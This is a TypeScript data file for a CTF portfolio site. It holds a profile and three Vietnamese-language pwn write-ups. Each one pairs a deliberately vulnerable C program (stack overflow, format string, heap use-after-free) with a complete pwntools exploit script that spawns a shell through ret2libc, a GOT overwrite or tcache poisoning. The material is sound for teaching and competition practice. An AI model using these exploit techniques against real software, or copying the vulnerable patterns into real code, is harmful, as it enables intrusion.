import { Writeup, ProfileStats } from './types';

export const initialProfile: ProfileStats = {
  handle: "NhanSigma",
  avatarUrl: "", // We can use an inline design or default generated dynamic avatar
  team: "Học viện kĩ thuật mật mã ( KMP )",
  rankGlobal: "#1102",
  customStatus: "struct user_state { volatile bool pwned = false; };",
  ctfscore: 2218,
  socials: {
    github: "https://github.com/NhanSigma",
    twitter: "https://twitter.com/NhanSigma",
    ctftime: "https://dreamhack.io/mypage",
    email: "nhansigma2000@gmail.com",
  },
  achievements: []
};

export const initialWriteups: Writeup[] = [
  {
    id: "1",
    title: "SVATTT 2024 - pwn_warmup: Stack Buffer Overflow & ret2libc Base",
    event: "SVATTT CTF 2024",
    date: "2024-11-12",
    difficulty: "Easy",
    tags: ["Stack Overflow", "ret2libc", "ASLR Bypass", "Linux x64"],
    score: 100,
    author: "NhanSigma",
    description: "Một bài khởi động kinh điển minh họa lỗi Stack Buffer Overflow trên kiến trúc x86-64 khi chương trình sử dụng hàm `gets()` để nhận đầu vào không giới hạn kích thước, cho phép ghi đè địa chỉ trở về (Return Address) để thực thi kỹ thuật ret2libc.",
    vulnSummary: "Chương trình sử dụng hàm cực kỳ nguy hiểm là `gets(buffer)`. Vì `gets()` không giới hạn kích thước dữ liệu đọc vào, ta nhập vào độ dài lớn hơn kích thước buffer được cấp phát trên Stack (64 bytes). Điều này giúp ghi đè dữ liệu lên Save Frame Pointer (RBP) và Saved Return Address (RIP). Do chương trình được biên dịch với full bảo mật NX (No-Execute) và ASLR (Address Space Layout Randomization) nhưng không có Stack Canary, ta có thể xây dựng ROP chain để leak địa chỉ libc thông qua hàm `puts(puts_got)` sau đó quay lại hàm `main()` để gọi `system('/bin/sh')` cực kỳ mượt mà.",
    sourceCode: `#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void init_challenge() {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
}

int main() {
    char buffer[64];
    init_challenge();
    
    printf("Chào mừng đến với SVATTT Pwnable!\\n");
    printf("Hãy gửi cho tôi payload của bạn: ");
    
    // VŨ KHÍ HỦY DIỆT HÀNG LOẠT: gets()
    gets(buffer); 
    
    printf("Đã nhận đầu vào của bạn! Tạm biệt.\\n");
    return 0;
}`,
    exploitScript: `from pwn import *

# Khởi tạo tiến trình mục tiêu (Local vs Remote)
# r = process('./pwn_warmup')
# r = remote('pwn.svattt.org', 1337)

context.binary = elf = ELF('./pwn_warmup')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6') # Thay thế bằng libc server cung cấp

# --- THIẾT LẬP CÁC GADGET ĐỂ DỰNG ROP CHAIN ---
# Ta cần 'pop rdi; ret' gadget để đưa tham số vào thanh ghi RDI (x64 calling convention)
rop = ROP(elf)
POP_RDI = rop.find_gadget(['pop rdi', 'ret'])[0]
RET = rop.find_gadget(['ret'])[0] # Tránh lỗi lệch stack (stack alignment) 16 bytes trên Ubuntu mới

log.info(f"Pop RDI gadget: {hex(POP_RDI)}")

# --- STAGE 1: LEAK LIBCBASE ADDRESS ---
# Kích thước buffer là 64 bytes. Thêm 8 bytes ghi đè RBP = 72 bytes padding.
padding = b'A' * 72

payload1 = padding
payload1 += p64(POP_RDI)
payload1 += p64(elf.got['puts'])     # Tham số thứ nhất: ptr của puts() trong bảng GOT
payload1 += p64(elf.plt['puts'])     # Gọi puts(puts_got) để in ra địa chỉ thực tế của puts
payload1 += p64(elf.symbols['main'])  # Quay về main để tiếp tục khai thác Stage 2

r.sendlineafter(b"Hãy gửi cho tôi payload của bạn: ", payload1)

# Đọc địa chỉ libc leak
r.recvuntil(b"Đã nhận đầu vào của bạn! Tạm biệt.\\n")
leak = u64(r.recvline().strip().ljust(8, b'\\x00'))
libc.address = leak - libc.symbols['puts']
log.success(f"Địa chỉ cơ sở của Libc (Base): {hex(libc.address)}")

# Tìm địa chỉ system và chuỗi /bin/sh trong libc đã leak
system_addr = libc.symbols['system']
bin_sh_addr = next(libc.search(b'/bin/sh'))

# --- STAGE 2: THỰC THI SYSTEM('/BIN/SH') ---
payload2 = padding
payload2 += p64(RET)                 # Căn lề stack 16-bytes (gọi system hay bị crash nếu thiếu)
payload2 += p64(POP_RDI)
payload2 += p64(bin_sh_addr)         # RDI = ptr '/bin/sh'
payload2 += p64(system_addr)         # Gọi system('/bin/sh')

r.sendlineafter(b"Hãy gửi cho tôi payload của bạn: ", payload2)
r.interactive()`,
    retAddressOffset: 72,
    canaryOffset: 0,
    memorySimulatorEnabled: true
  },
  {
    id: "2",
    title: "KMA CTF 2024 - SecretNotes: Format String Memory Leak & GOT Overwrite",
    event: "KMA CTF 2024",
    date: "2024-05-20",
    difficulty: "Medium",
    tags: ["Format String", "GOT Overwrite", "Pointer Leak", "printf"],
    score: 250,
    author: "NhanSigma",
    description: "Khai thác lỗ hổng định dạng chuỗi (Format String Vulnerability) định vị trên ngăn xếp để đọc dữ liệu bảo mật, đồng thời thực hiện viết dữ liệu tùy ý (Arbitrary Write) vào bảng địa chỉ liên kết GOT nhằm hijack chương trình.",
    vulnSummary: "Lỗi xảy ra tại dòng lệnh \`printf(user_input)\` khi lập trình viên quên không cung cấp chuỗi định dạng (Format String) cụ thể như \`printf(\"%s\", user_input)\`. Điều này cho phép user truyền vào các ký tự kiểm soát định dạng của printf. Ta sử dụng \`%p\` để leak các con trỏ quan trọng trên Stack gồm: canary, libc_start_main, và stack pointer. Đồng thời dùng chỉ thị ghi \`%n\` (hoặc các biến thể \`%hhn\` / \`%hn\`) để ghi đè địa chỉ của hàm \`exit()\` trong bảng Global Offset Table (GOT) thành địa chỉ của hàm gọi shell nằm ngay trong code hoặc hàm \`system()\` trong thư viện libc.",
    sourceCode: `#include <stdio.h>
#include <stdlib.h>
#include <string.h>

void win() {
    printf("Tuyệt vời! Đây là shell dành cho bạn:\\n");
    system("/bin/sh");
}

int main() {
    char username[40];
    char feedback[128];
    
    setvbuf(stdout, NULL, _IONBF, 0);
    
    printf("Nhập tên đăng nhập của bạn: ");
    fgets(username, sizeof(username), stdin);
    username[strcspn(username, "\\n")] = 0;
    
    printf("Xin chào %s! Hãy gửi phản hồi cho chúng tôi: \\n", username);
    
    // Đọc feedback của người dùng
    fgets(feedback, sizeof(feedback), stdin);
    
    // FORMAT STRING VULNERABILITY!
    printf(feedback); 
    
    printf("\\nCảm ơn phản hồi! Chương trình sẽ thoát.\\n");
    exit(0);
}`,
    exploitScript: `from pwn import *

# Khởi tạo tiến trình
context.binary = elf = ELF('./secret_notes')

# Tìm offset của chuỗi feedback trên Stack bằng cách gửi chuỗi chuẩn: AAAA-%p-%p-%p...
# Ví dụ ta tìm được offset bắt đầu định dạng của feedback nằm tại vị trí thứ 6 trên Stack

# Ta mục tiêu ghi đè địa chỉ hàm \`exit()\` trong GOT thành địa chỉ hàm \`win()\`
exit_got = elf.got['exit']
win_addr = elf.symbols['win']

log.info(f"Target Exit GOT: {hex(exit_got)}")
log.info(f"Target Win function: {hex(win_addr)}")

# Tạo payload tự động bằng thư viện pwntools (vô cùng chuẩn xác)
# Định dạng: { vần_địa_chỉ : giá_trị_mới }
payload = fmtstr_payload(6, {exit_got: win_addr})

r = process('./secret_notes')
r.sendlineafter(b"Nhập tên đăng nhập của bạn: ", b"CyberSec")
r.sendlineafter(b"Hãy gửi phản hồi cho chúng tôi: \\n", payload)

# Nhận shell
r.interactive()`,
    retAddressOffset: 0,
    canaryOffset: 0,
    memorySimulatorEnabled: false
  },
  {
    id: "3",
    title: "HCMUS CTF Final - BabyHeap: tcache poisoning (UAF)",
    event: "HCMUS CTF Final",
    date: "2023-10-05",
    difficulty: "Hard",
    tags: ["Heap Exploitation", "Use After Free", "tcache poisoning", "Double Free"],
    score: 550,
    author: "NhanSigma",
    description: "Một thử thách pwn Heap kinh điển áp dụng lỗ hổng Use After Free (UAF) và Double Free để tấn công cơ chế bộ đệm tcache của glibc 2.31+ nhằm phân bổ Chunk tại một vùng nhớ bất kỳ (Arbitrary Allocation), ghi đè __free_hook thành system.",
    vulnSummary: "Chương trình cung cấp cơ chế quản lý ghi chú (Add, Show, Delete, Edit). Trong hàm Delete, lập trình viên giải phóng (free) con trỏ chunk nhưng lại quên gán con trỏ đó về NULL (Dangling Pointer). Điều này dẫn tới lỗ hổng Use After Free (UAF) khi ta vẫn có thể Edit hoặc Show ô nhớ sau khi đã giải phóng, đồng thời cho phép giải phóng 2 lần liên tiếp (Double Free) đưa chunk vào tcache bin 2 lần. Từ glibc 2.27 trở đi, tcache bin lưu trữ các chunk đơn dưới dạng danh sách liên kết đơn. Khi một chunk bị Double Free, ta chỉnh sửa vùng đệm để thay đổi trường con trỏ 'next' (forward pointer - fd) trỏ vào mục tiêu mong muốn như \`__free_hook\`. Khi phân bổ (malloc) liên tiếp 2 lần, ta sẽ lấy ra được một chunk nằm đúng tại \`__free_hook\` và ghi đè địa chỉ này thành hàm \`system()\`.",
    sourceCode: `#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

char* chunks[10];
int sizes[10];

void menu() {
    printf("\\n=== BABY HEAP MANAGER ===\\n");
    printf("1. Thêm ghi chú (Malloc)\\n");
    printf("2. Xem ghi chú (Show/UAF leak)\\n");
    printf("3. Xóa ghi chú (Free/Dangling pointer)\\n");
    printf("4. Sửa ghi chú (Edit/UAF write)\\n");
    printf("5. Thoát\\n");
    printf("Lựa chọn của bạn: ");
}

void add_chunk() {
    int idx, size;
    printf("Nhập index (0-9): ");
    scanf("%d", &idx);
    printf("Nhập kích thước: ");
    scanf("%d", &size);
    chunks[idx] = malloc(size);
    sizes[idx] = size;
    printf("Nhập nội dung: ");
    read(0, chunks[idx], size);
}

void show_chunk() {
    int idx;
    printf("Nhập index: ");
    scanf("%d", &idx);
    if (chunks[idx]) {
        printf("Nội dung: %s\\n", chunks[idx]); // UAF READ! Không kiểm tra trạng thái free
    }
}

void delete_chunk() {
    int idx;
    printf("Nhập index: ");
    scanf("%d", &idx);
    if (chunks[idx]) {
        free(chunks[idx]); // FREE nhưng KHÔNG thiết lập chunks[idx] = NULL!
        printf("Đã xóa!\\n");
    }
}

void edit_chunk() {
    int idx;
    printf("Nhập index: ");
    scanf("%d", &idx);
    if (chunks[idx]) {
        printf("Sửa nội dung: ");
        read(0, chunks[idx], sizes[idx]); // UAF WRITE! Sửa dữ liệu đã free
    }
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    int choice;
    while(1) {
        menu();
        if (scanf("%d", &choice) <= 0) break;
        if (choice == 1) add_chunk();
        else if (choice == 2) show_chunk();
        else if (choice == 3) delete_chunk();
        else if (choice == 4) edit_chunk();
        else break;
    }
    return 0;
}`,
    exploitScript: `from pwn import *

# Khởi chạy tiến trình
r = process('./baby_heap')
# libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

def add(idx, size, content):
    r.sendlineafter(b"Lựa chọn của bạn: ", b"1")
    r.sendlineafter(b"Nhập index (0-9): ", str(idx).encode())
    r.sendlineafter(b"Nhập kích thước: ", str(size).encode())
    r.sendafter(b"Nhập nội dung: ", content)

def show(idx):
    r.sendlineafter(b"Lựa chọn của bạn: ", b"2")
    r.sendlineafter(b"Nhập index: ", str(idx).encode())
    r.recvuntil(b"Nội dung: ")
    return r.recvline().strip()

def delete(idx):
    r.sendlineafter(b"Lựa chọn của bạn: ", b"3")
    r.sendlineafter(b"Nhập index: ", str(idx).encode())

def edit(idx, content):
    r.sendlineafter(b"Lựa chọn của bạn: ", b"4")
    r.sendlineafter(b"Nhập index: ", str(idx).encode())
    r.sendafter(b"Sửa nội dung: ", content)

# --- KHỞI ĐẦU ĐỂ LEAK ĐỊA CHỈ LIBC ---
# Phân bổ chunk lớn vượt kích thước tcache bin (e.g., 0x500 byte) để đi vào Unsorted Bin
add(0, 0x500, b"A"*8)
add(1, 0x10, b"B"*8) # Guard chunk ngăn không cho chunk 0 gộp vào top chunk khi free

delete(0) # Đưa chunk 0 vào unsorted bin, con trỏ fd, bk của nó sẽ trỏ tới main_arena trong libc

# Đọc leak từ chunk 0 (bị UAF read)
libc_leak = u64(show(0).ljust(8, b'\\x00'))
libc_base = libc_leak - 0x1ecbe0 # Tùy thuộc offset main_arena cụ thể trong phiên bản libc
log.success(f"Libc Base: {hex(libc_base)}")

free_hook = libc_base + 0x1eee48 # libc.symbols['__free_hook']
system = libc_base + 0x52290     # libc.symbols['system']

# --- TCACHE POISONING (UAF WRITE) ---
# Sử dụng size chuẩn của tcache bin (ví dụ size 0x60)
add(2, 0x60, b"CCCC")
add(3, 0x60, b"DDDD")

delete(2) # Đưa chunk 2 vào tcache list
edit(2, p64(free_hook)) # Ghi đè con trỏ 'next' trong tcache của chunk 2 hướng thẳng về __free_hook

# Thực hiện malloc 2 lần kích thước 0x60 để tcache lấy ra __free_hook
add(4, 0x60, b"/bin/sh\\x00") # Chunk 2 được tái phân bổ
add(5, 0x60, p64(system))    # Malloc trỏ trúng vị trí "__free_hook"! Ghi đè thành system

# Kích hoạt system("/bin/sh") bằng cách free chunk 4 (nơi lưu trữ từ khóa "/bin/sh")
delete(4)

r.interactive()`,
    retAddressOffset: 0,
    canaryOffset: 0,
    memorySimulatorEnabled: false
  }
];
